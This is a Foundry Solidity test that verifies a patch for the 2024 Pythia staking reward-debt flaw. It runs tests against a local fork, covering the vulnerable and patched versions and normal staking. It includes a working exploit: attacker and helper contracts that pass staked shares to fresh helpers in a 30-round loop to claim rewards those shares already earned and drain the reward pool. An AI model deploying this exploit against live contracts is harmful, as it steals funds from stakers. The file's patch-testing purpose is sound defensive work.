// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Pythia staking (Sep 2024) reward-debt reset.
//
// The fix (patch/fix.diff): PythiaTokenStaking overrides ERC20 _update() and, for a
// transfer (from and to both non-zero), calls the base contract's existing
// adjustPointsForTransfer(from, to, value). The reward debt (pointsCorrection) then
// moves with the SPythia shares, so a fresh address that receives shares cannot claim
// the rewards those shares already earned. mint()/burn() still call super._update()
// directly, so their accounting is unchanged.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled
// with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-09-Pythia_exp --match-path test/Pythia_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPythiaStakingLike is IERC20Like {
    function stake(uint256 amount) external;
    function unstake() external;
    function claimRewards() external;
    function distributeRewards() external;
    function getRedeemablePayouts(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function distributor() external view returns (address);
    function epoch() external view returns (uint256 length, uint256 end, uint256 distributed);
    function escrowPortion() external view returns (uint256);
}

interface IUniswapV2RouterLike {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;
}

interface IDistributorLike {
    function distributor(uint256 timePassed) external returns (uint256);
}

IPythiaStakingLike constant STAKING = IPythiaStakingLike(0xe2910b29252F97bb6F3Cc5E66BfA0551821C7461);
IERC20Like constant PYTHIA = IERC20Like(0x66149ab384Cc066FB9E6bC140F1378D1015045E9);
address constant ESCROW = 0x0EF1C026c6Ed555432a39Ae2b5D8c246e75eF75e;
address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

/// The DeFiHackLabs attack from test/Pythia_exp.sol (AttackContract + Helper), unchanged
/// apart from the names, so it can run against both versions.
contract PythiaWashAttacker {
    address attacker;

    constructor() {
        attacker = msg.sender;
    }

    function stake() public payable {
        address[] memory path = new address[](2);
        path[0] = WETH;
        path[1] = address(PYTHIA);
        IUniswapV2RouterLike(ROUTER).swapExactETHForTokensSupportingFeeOnTransferTokens{value: 0.5 ether}(
            10 * 1e18, path, address(this), block.timestamp
        );
        uint256 bal = PYTHIA.balanceOf(address(this));
        PYTHIA.approve(address(STAKING), type(uint256).max);
        STAKING.stake(bal);
    }

    function claimRewards() public {
        for (uint256 i = 0; i < 30; i++) {
            uint256 stakeBal = STAKING.balanceOf(address(this));
            PythiaWashHelper helper = new PythiaWashHelper();
            STAKING.transfer(address(helper), stakeBal);
            helper.attack();
            uint256 bal = PYTHIA.balanceOf(address(this));
            STAKING.stake(bal);
        }
        STAKING.transfer(attacker, STAKING.balanceOf(address(this)));
    }
}

contract PythiaWashHelper {
    function attack() public {
        uint256 stakeBal = STAKING.balanceOf(address(this));
        STAKING.claimRewards();
        uint256 bal = PYTHIA.balanceOf(address(this));
        PYTHIA.transfer(msg.sender, bal);
        STAKING.transfer(msg.sender, stakeBal);
    }
}

contract PythiaPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe2910b29252f97bb6f3cc5e66bfa0551821c7461.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20667429 - 1);
        vm.label(address(STAKING), "PythiaTokenStaking");
        vm.label(address(PYTHIA), "PYTHIA");
        vm.label(ESCROW, "PythiaEscrowRewards");
    }

    function _applyPatch() internal {
        vm.etch(address(STAKING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same setup as the PoC: deal 1 ETH, buy PYTHIA with 0.5 ETH and stake it.
    function _deployAndStake() internal returns (PythiaWashAttacker attacker, uint256 staked) {
        vm.deal(address(this), 1 ether);
        // CREATE2: the fork state already has code at this test's first CREATE address
        // (the original testExploit() fails offline with CreateCollision for that reason).
        attacker = new PythiaWashAttacker{salt: bytes32(uint256(1))}();
        attacker.stake{value: 0.5 ether}();
        staked = STAKING.balanceOf(address(attacker));
    }

    /// Control: on the original code the wash loop inflates the attacker's stake 2.5x out
    /// of the pool's reward reserve.
    function test_vulnerable_washDrainsRewardReserve() public {
        (PythiaWashAttacker attacker, uint256 staked) = _deployAndStake();
        uint256 poolBefore = PYTHIA.balanceOf(address(STAKING));
        attacker.claimRewards();
        uint256 got = STAKING.balanceOf(address(this));
        uint256 poolAfter = PYTHIA.balanceOf(address(STAKING));
        emit log_named_decimal_uint("vulnerable: SPythia staked", staked, 18);
        emit log_named_decimal_uint("vulnerable: SPythia after wash", got, 18);
        emit log_named_decimal_uint("vulnerable: staking PYTHIA before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: staking PYTHIA after", poolAfter, 18);
        assertEq(got, 880095670488019990059, "the PoC's 880.0957 SPythia");
        assertGt(got, (staked * 25) / 10, "stake inflated 2.5x");
        // Re-staked rewards come back into the contract, so the net PYTHIA that left
        // (escrow locks + nothing else) is the escrowed half of every claim.
        assertLt(poolAfter, poolBefore, "reward reserve drained");
    }

    /// The patched contract: the same attack reverts in its first cycle (the fresh Helper
    /// claims nothing, so the attacker's re-stake is stake(0)), and nothing leaves the pool.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (PythiaWashAttacker attacker, uint256 staked) = _deployAndStake();
        uint256 poolBefore = PYTHIA.balanceOf(address(STAKING));
        uint256 escrowBefore = PYTHIA.balanceOf(ESCROW);
        uint256 supplyBefore = STAKING.totalSupply();

        vm.expectRevert(bytes("Amount must be greater than 0"));
        attacker.claimRewards();

        emit log_named_decimal_uint("patched: attacker SPythia", STAKING.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: staking PYTHIA before", poolBefore, 18);
        emit log_named_decimal_uint("patched: staking PYTHIA after", PYTHIA.balanceOf(address(STAKING)), 18);
        assertEq(STAKING.balanceOf(address(attacker)), staked, "attacker keeps only its own stake");
        assertEq(STAKING.balanceOf(address(this)), 0, "nothing swept to the attacker EOA");
        assertEq(STAKING.totalSupply(), supplyBefore, "no SPythia minted from rewards");
        assertEq(PYTHIA.balanceOf(address(STAKING)), poolBefore, "reward reserve intact");
        assertEq(PYTHIA.balanceOf(ESCROW), escrowBefore, "nothing escrowed");

        // Even without the final stake(0), a fresh recipient of the shares has nothing to claim.
        address fresh = makeAddr("fresh");
        vm.prank(address(attacker));
        STAKING.transfer(fresh, staked);
        assertEq(STAKING.getRedeemablePayouts(fresh), 0, "fresh holder inherits the reward debt");
    }

    /// A reward distribution, simulated by mocking the distributor (its code and the
    /// epoch length are not in the sparse fork snapshot): the staking contract's own
    /// distributeRewards() books `amount` into shareBasedPoints. Afterwards the mock
    /// returns 0, so later claimRewards() calls distribute nothing.
    function _distribute(uint256 amount) internal {
        address dist = STAKING.distributor();
        if (dist.code.length == 0) vm.etch(dist, hex"00");
        bytes memory sel = abi.encodeWithSelector(IDistributorLike.distributor.selector);
        vm.mockCall(dist, sel, abi.encode(amount));
        (, uint256 end,) = STAKING.epoch();
        if (block.timestamp < end) vm.warp(end);
        STAKING.distributeRewards();
        vm.mockCall(dist, sel, abi.encode(uint256(0)));
    }

    /// The patch keeps staking working: rewards accrue pro rata, a transfer carries the
    /// sender's earned rewards with the sender and future rewards with the new holder,
    /// and claim / unstake still pay out.
    function test_patched_transferKeepsRewardsWithTheirEarner() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(PYTHIA), alice, 100 ether);
        vm.startPrank(alice);
        PYTHIA.approve(address(STAKING), type(uint256).max);
        STAKING.stake(100 ether);
        vm.stopPrank();
        assertEq(STAKING.balanceOf(alice), 100 ether);
        assertEq(STAKING.getRedeemablePayouts(alice), 0, "no rewards from before the stake");

        uint256 total = STAKING.totalSupply();
        _distribute(10 ether);
        uint256 aliceEarned = STAKING.getRedeemablePayouts(alice);
        assertApproxEqAbs(aliceEarned, (10 ether * 100 ether) / total, 2, "alice earns her pro-rata share");
        assertGt(aliceEarned, 0);

        // Alice moves half her stake to bob: her earned rewards stay with her, bob gets none.
        vm.prank(alice);
        STAKING.transfer(bob, 50 ether);
        assertEq(STAKING.balanceOf(bob), 50 ether);
        assertApproxEqAbs(STAKING.getRedeemablePayouts(alice), aliceEarned, 1, "alice keeps what she earned");
        assertEq(STAKING.getRedeemablePayouts(bob), 0, "bob cannot claim alice's past rewards");

        // The next distribution is shared by both holders of the moved shares.
        _distribute(10 ether);
        uint256 perHalf = (10 ether * 50 ether) / total;
        assertApproxEqAbs(STAKING.getRedeemablePayouts(bob), perHalf, 2, "bob earns on his new shares");
        assertApproxEqAbs(STAKING.getRedeemablePayouts(alice), aliceEarned + perHalf, 3, "alice earns on hers");

        // Claim and unstake still work.
        uint256 aliceOwed = STAKING.getRedeemablePayouts(alice);
        uint256 aliceBefore = PYTHIA.balanceOf(alice);
        vm.prank(alice);
        STAKING.claimRewards();
        uint256 nonEscrowed = aliceOwed - (aliceOwed * STAKING.escrowPortion()) / 1e18;
        assertEq(PYTHIA.balanceOf(alice) - aliceBefore, nonEscrowed, "alice paid her non-escrowed rewards");
        assertEq(STAKING.getRedeemablePayouts(alice), 0, "nothing left to claim");

        uint256 bobBefore = PYTHIA.balanceOf(bob);
        vm.prank(bob);
        STAKING.unstake();
        assertEq(STAKING.balanceOf(bob), 0, "bob's shares burned");
        assertGt(PYTHIA.balanceOf(bob) - bobBefore, 45 ether, "bob gets his 50 PYTHIA back (minus any withdraw fee)");
    }
}
